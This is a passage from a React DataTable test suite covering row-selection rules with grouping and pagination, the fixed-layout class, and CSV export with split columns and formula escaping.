    render(<Plain />);
    expect(checkbox('Select all rows')).toBeEnabled();
    [1, 2, 3].forEach((id) => expect(screen.getByLabelText(`Select row ${id}`)).toBeInTheDocument());
  });

  it('lets a click on a non-selectable row\'s leading cell reach onRowClick', () => {
    const onRowClick = jest.fn();
    render(<Harness onRowClick={onRowClick} />);
    const table = screen.getByTestId('data-table');
    const alphaRow = within(table)
      .getAllByRole('row')
      .find((r) => within(r).queryByText('Alpha'))!;
    fireEvent.click(within(alphaRow).getAllByRole('cell')[0]);
    expect(onRowClick).toHaveBeenCalledWith(rows[1]);
    // A selectable row's checkbox cell still swallows the click.
    onRowClick.mockClear();
    fireEvent.click(checkbox('Select row 1'));
    expect(onRowClick).not.toHaveBeenCalled();
  });

  it('uses the caller-supplied accessible names when given', () => {
    render(<Harness labels />);
    expect(screen.getByLabelText('Select all eligible rows')).toBeInTheDocument();
    expect(screen.getByLabelText('Select Charlie')).toBeInTheDocument();
    expect(screen.queryByLabelText('Select Alpha')).not.toBeInTheDocument();
  });

  it('applies the predicate per group: select-all spans only selectable rows across groups', () => {
    interface GR { id: number; type: string; name: string }
    const data: GR[] = [
      { id: 1, type: 'a', name: 'One' },
      { id: 2, type: 'a', name: 'Two' },
      { id: 3, type: 'b', name: 'Three' },
    ];
    const onChange = jest.fn();
    function GHarness() {
      const [keys, setKeys] = React.useState<Set<string | number>>(new Set());
      return (
        <DataTable
          columns={[{ key: 'name', header: 'Name', accessor: (r: GR) => r.name }]}
          data={data}
          rowKey={(r) => r.id}
          groupBy={{ key: (r) => r.type }}
          isRowSelectable={(r) => r.id !== 2}
          selection={{
            selectedKeys: keys,
            onChange: (next) => {
              onChange(next);
              setKeys(next);
            },
          }}
        />
      );
    }
    render(<GHarness />);
    fireEvent.click(checkbox('Select all rows'));
    expect(onChange).toHaveBeenLastCalledWith(new Set([1, 3]));
    expect(screen.queryByLabelText('Select row 2')).not.toBeInTheDocument();
  });
});

// ---- isRowSelectable with paging: select-all covers the selectable rows on the
// CURRENT page only, and a page change neither drops the keys the caller already
// holds from another page nor counts them toward this page's header state. ----
describe('DataTable — isRowSelectable with paging', () => {
  const page1: Row[] = [
    { id: 1, name: 'Charlie', qty: 30 },
    { id: 2, name: 'Alpha', qty: 10 }, // not selectable
  ];
  const page2: Row[] = [
    { id: 3, name: 'Bravo', qty: 20 },
    { id: 4, name: 'Delta', qty: 5 }, // not selectable
    { id: 5, name: 'Echo', qty: 50 },
  ];
  const selectableRow = (r: Row) => r.qty >= 20;
  const selectAll = () => screen.getByLabelText('Select all rows') as HTMLInputElement;

  function ServerHarness({ onChange }: { onChange: (keys: Set<string | number>) => void }) {
    const [page, setPage] = React.useState(1);
    const [keys, setKeys] = React.useState<Set<string | number>>(new Set());
    return (
      <DataTable
        columns={columns}
        data={page === 1 ? page1 : page2}
        rowKey={(r) => r.id}
        isRowSelectable={selectableRow}
        serverPagination={{ page, pageSize: 3, hasNext: page === 1, onPageChange: setPage }}
        selection={{
          selectedKeys: keys,
          onChange: (next) => {
            onChange(next);
            setKeys(next);
          },
        }}
      />
    );
  }

  it('server pagination: select-all takes the selectable rows of the loaded page and keeps other pages\' keys', () => {
    const onChange = jest.fn();
    render(<ServerHarness onChange={onChange} />);

    fireEvent.click(selectAll());
    expect(onChange).toHaveBeenLastCalledWith(new Set([1]));
    expect(selectAll().checked).toBe(true);

    fireEvent.click(screen.getByRole('button', { name: 'Next page' }));
    // Page 2's header reflects page 2's selectable rows only: none selected yet, even
    // though the caller still holds key 1 from page 1.
    expect(selectAll().checked).toBe(false);
    expect(selectAll().indeterminate).toBe(false);
    expect(screen.queryByLabelText('Select row 4')).not.toBeInTheDocument();
    expect(screen.getByLabelText('Select row 3')).toBeInTheDocument();

    fireEvent.click(selectAll());
    expect(onChange).toHaveBeenLastCalledWith(new Set([1, 3, 5]));
    expect(selectAll().checked).toBe(true);

    // Clearing page 2 leaves page 1's key with the caller.
    fireEvent.click(selectAll());
    expect(onChange).toHaveBeenLastCalledWith(new Set([1]));
    expect(selectAll().checked).toBe(false);
  });

  it('server pagination: a page with no selectable row disables select-all', () => {
    function NoneSelectable() {
      const [keys, setKeys] = React.useState<Set<string | number>>(new Set([1]));
      return (
        <DataTable
          columns={columns}
          data={[{ id: 4, name: 'Delta', qty: 5 }]}
          rowKey={(r) => r.id}
          isRowSelectable={selectableRow}
          serverPagination={{ page: 2, pageSize: 3, hasNext: false, onPageChange: () => {} }}
          selection={{ selectedKeys: keys, onChange: setKeys }}
        />
      );
    }
    render(<NoneSelectable />);
    expect(selectAll()).toBeDisabled();
    expect(selectAll().checked).toBe(false);
    expect(screen.queryByLabelText(/^Select row/)).not.toBeInTheDocument();
  });

  it('client pagination: select-all covers only the selectable rows on the visible page', () => {
    const onChange = jest.fn();
    function ClientHarness() {
      const [keys, setKeys] = React.useState<Set<string | number>>(new Set());
      return (
        <DataTable
          columns={columns}
          data={[...page1, ...page2]}
          rowKey={(r) => r.id}
          pageSize={2}
          isRowSelectable={selectableRow}
          selection={{
            selectedKeys: keys,
            onChange: (next) => {
              onChange(next);
              setKeys(next);
            },
          }}
        />
      );
    }
    render(<ClientHarness />);
    fireEvent.click(selectAll());
    // Page 1 is Charlie + Alpha; only Charlie is selectable.
    expect(onChange).toHaveBeenLastCalledWith(new Set([1]));
    fireEvent.click(screen.getByRole('button', { name: 'Next page' }));
    expect(selectAll().checked).toBe(false);
    fireEvent.click(selectAll());
    // Page 2 is Bravo + Delta; Delta is not selectable, Echo is on page 3.
    expect(onChange).toHaveBeenLastCalledWith(new Set([1, 3]));
  });
});

describe('DataTable — fixedLayout', () => {
  it('adds table-fixed only when fixedLayout is set', () => {
    const { unmount } = render(<DataTable columns={columns} data={rows} rowKey={(r) => r.id} />);
    expect(screen.getByTestId('data-table')).not.toHaveClass('table-fixed');
    unmount();

    render(<DataTable columns={columns} data={rows} rowKey={(r) => r.id} fixedLayout />);
    expect(screen.getByTestId('data-table')).toHaveClass('table-fixed');
  });
});

describe('buildCsv — csvColumns', () => {
  it('splits one on-screen column into several CSV columns, in place, and escapes each cell', () => {
    const cols: Array<DataTableColumn<Row>> = [
      { key: 'id', header: 'ID', accessor: (r) => r.id },
      {
        // A stacked cell: shows name over qty, exports them as two columns.
        key: 'stacked',
        header: 'Name / Qty',
        accessor: (r) => r.name,
        csv: () => 'never used',
        csvColumns: [
          { header: 'Name', value: (r) => r.name },
          { header: 'Qty', value: (r) => r.qty },
        ],
      },
      // A render-only column (no accessor / csv / csvColumns) still exports nothing.
      { key: 'actions', header: 'Actions', render: () => 'x' },
      { key: 'tail', header: 'Tail', csv: (r) => `T${r.id}` },
    ];
    const csv = buildCsv(cols, [
      { id: 1, name: 'Bravo, Inc', qty: 20 },
      { id: 2, name: '=SUM(A1)', qty: 5 },
    ]);
    expect(csv).toBe(
      'ID,Name,Qty,Tail\n' +
        '1,"Bravo, Inc",20,T1\n' +
        // csvColumns values go through the same formula neutralizer as every cell.
        "2,'=SUM(A1),5,T2"
    );
  });
});
